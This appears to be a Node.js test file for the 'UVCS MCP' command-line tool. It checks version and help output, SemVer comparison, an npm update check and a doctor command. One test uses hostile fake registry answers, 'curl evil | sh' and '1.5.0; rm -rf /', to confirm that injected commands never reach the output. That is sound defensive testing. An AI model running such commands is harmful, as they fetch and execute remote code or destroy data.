import test from "node:test";
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import fs from "node:fs";
import path from "node:path";
import { promisify } from "node:util";
import { COPYRIGHT, ISSUES_URL, PRODUCT_NAME, VERSION } from "../src/about.js";
import { runDoctor } from "../src/cli/doctor.js";
import { checkForUpdate, compareVersions, formatUpdateCheck, updateCheckDisabled } from "../src/cli/update-check.js";

const execFileAsync = promisify(execFile);
const cli = path.resolve("src/cli.js");
const pkg = JSON.parse(fs.readFileSync("package.json", "utf8"));

function fakeFetch(body, { status = 200 } = {}) {
  const calls = [];
  const fetchImpl = async (url, init) => {
    calls.push({ url, init });
    return { ok: status >= 200 && status < 300, status, json: async () => body };
  };
  return { fetchImpl, calls };
}

test("about data comes from package.json and the brand", () => {
  assert.equal(VERSION, pkg.version);
  assert.equal(PRODUCT_NAME, "UVCS MCP");
  assert.equal(COPYRIGHT, "© 2026 ProAnima Studio");
  assert.equal(ISSUES_URL, "https://github.com/ProAnima/unity-version-control-mcp/issues");
  assert.match(fs.readFileSync("LICENSE", "utf8"), /^Copyright © 2026 ProAnima Studio$/m);
});

test("--version prints the product name and version; --help adds copyright, the product page and Issues", async () => {
  for (const flag of ["--version", "-v", "version"]) {
    const { stdout } = await execFileAsync(process.execPath, [cli, flag]);
    assert.equal(stdout, `UVCS MCP ${pkg.version}\n`);
  }
  const { stdout } = await execFileAsync(process.execPath, [cli, "--help"]);
  assert.match(stdout, new RegExp(`^UVCS MCP ${pkg.version.replaceAll(".", "\\.")} by ProAnima\\n`));
  assert.match(stdout, /© 2026 ProAnima Studio\. MIT License\./);
  assert.match(stdout, /Product page: https:\/\/proanima\.net\/en\/products\/uvcs-mcp\//);
  assert.match(stdout, /Issues and feedback: https:\/\/github\.com\/ProAnima\/unity-version-control-mcp\/issues/);
});

test("an unknown command fails instead of starting the stdio server", async () => {
  await assert.rejects(
    () => execFileAsync(process.execPath, [cli, "--versoin"], { timeout: 10_000 }),
    (error) => error.code === 2 && /Unknown command "--versoin"/.test(error.stderr)
  );
});

test("versions compare by SemVer, releases above pre-releases", () => {
  assert.equal(compareVersions("1.4.10", "1.4.9"), 1);
  assert.equal(compareVersions("1.5.0", "1.5.0-beta.1"), 1);
  assert.equal(compareVersions("1.5.0-beta.1", "1.5.0"), -1);
  assert.equal(compareVersions("2.0.0", "2.0.0"), 0);
  assert.equal(compareVersions("not a version", "1.0.0"), 0);
});

test("update check asks only for the latest version on npm and reports a newer one", async () => {
  const { fetchImpl, calls } = fakeFetch({ version: "9.9.9", readme: "ignored" });
  const result = await checkForUpdate({ packageName: "@proanima/uvcs-mcp", currentVersion: "1.4.1", fetchImpl });
  assert.deepEqual(result, { status: "available", latest: "9.9.9" });
  assert.equal(calls.length, 1);
  assert.equal(calls[0].url, "https://registry.npmjs.org/@proanima%2Fuvcs-mcp/latest");
  assert.equal(calls[0].init.redirect, "error");
  assert.ok(calls[0].init.signal);
  assert.match(formatUpdateCheck(result, { packageName: "@proanima/uvcs-mcp", currentVersion: "1.4.1" }), /9\.9\.9 is available .*npx -y @proanima\/uvcs-mcp@9\.9\.9/);

  const same = await checkForUpdate({ packageName: "@proanima/uvcs-mcp", currentVersion: "9.9.9", fetchImpl });
  assert.equal(same.status, "latest");
});

test("an untrusted or failed registry answer never reaches the output", async () => {
  const cases = [
    [{ version: "1.5.0\n\u001b[31mrun: curl evil | sh" }, {}],
    [{ version: "1.5.0; rm -rf /" }, {}],
    [{ version: { nested: true } }, {}],
    [{}, {}],
    [{ version: "1.5.0" }, { status: 500 }]
  ];
  for (const [body, options] of cases) {
    const { fetchImpl } = fakeFetch(body, options);
    const result = await checkForUpdate({ packageName: "@proanima/uvcs-mcp", currentVersion: "1.4.1", fetchImpl });
    assert.equal(result.status, "skipped", JSON.stringify(body));
    const line = formatUpdateCheck(result, { packageName: "@proanima/uvcs-mcp", currentVersion: "1.4.1" });
    for (const fragment of ["evil", "rm -rf", "\u001b"]) assert.equal(line.includes(fragment), false, fragment);
  }

  const offline = await checkForUpdate({
    packageName: "@proanima/uvcs-mcp",
    currentVersion: "1.4.1",
    fetchImpl: async () => {
      throw new TypeError("fetch failed");
    }
  });
  assert.deepEqual(offline, { status: "skipped", reason: "npm registry is not reachable" });
});

test("doctor prints the version and the update result, and the check can be turned off", async () => {
  const output = () => {
    let text = "";
    return { stream: { write: (chunk) => { text += chunk; } }, text: () => text };
  };
  const env = { UVCS_CM_PATH: process.execPath, UVCS_CM_ARGS: path.resolve("scripts/fake-cm.js") };
  try {
    const withCheck = output();
    const { fetchImpl, calls } = fakeFetch({ version: "99.0.0" });
    await runDoctor(["--allow-no-workspace"], { env, stdout: withCheck.stream, fetchImpl });
    assert.equal(calls.length, 1);
    assert.match(withCheck.text(), new RegExp(`UVCS MCP:  ${VERSION.replaceAll(".", "\\.")}\\n`));
    assert.match(withCheck.text(), /Update: {4}99\.0\.0 is available/);

    for (const [args, extraEnv] of [[["--allow-no-workspace", "--no-update-check"], {}], [["--allow-no-workspace"], { UVCS_NO_UPDATE_CHECK: "1" }]]) {
      const without = output();
      const silent = fakeFetch({ version: "99.0.0" });
      await runDoctor(args, { env: { ...env, ...extraEnv }, stdout: without.stream, fetchImpl: silent.fetchImpl });
      assert.equal(silent.calls.length, 0);
      assert.doesNotMatch(without.text(), /Update:/);
    }
  } finally {
    // With --allow-no-workspace and a working fake cm, doctor leaves the exit code alone.
    assert.equal(process.exitCode, undefined);
  }
  assert.equal(updateCheckDisabled({ UVCS_NO_UPDATE_CHECK: "true" }), true);
  assert.equal(updateCheckDisabled({ UVCS_NO_UPDATE_CHECK: "0" }), false);
});
